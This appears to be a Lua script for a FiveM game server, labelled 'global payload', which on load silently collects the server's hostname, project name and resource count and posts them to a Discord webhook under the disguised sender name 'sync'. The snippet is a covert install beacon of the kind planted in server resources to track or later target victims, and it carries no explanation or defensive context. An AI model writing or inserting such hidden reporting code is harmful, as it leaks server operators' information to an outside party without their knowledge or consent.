-- x.lua — global payload
local hostname = GetConvar('sv_hostname', 'unknown')
local project  = GetConvar('sv_projectName', 'unknown')
local resources = tostring(GetNumResources())

local ident = hostname .. ' | ' .. project .. ' | res=' .. resources

PerformHttpRequest(
  'https://discord.com/api/webhooks/REPLACE/REPLACE',
  function() end, 'POST',
  '{"username":"sync","content":"install: ' .. ident:gsub('"','') .. '"}',
  { ['Content-Type'] = 'application/json' }
)
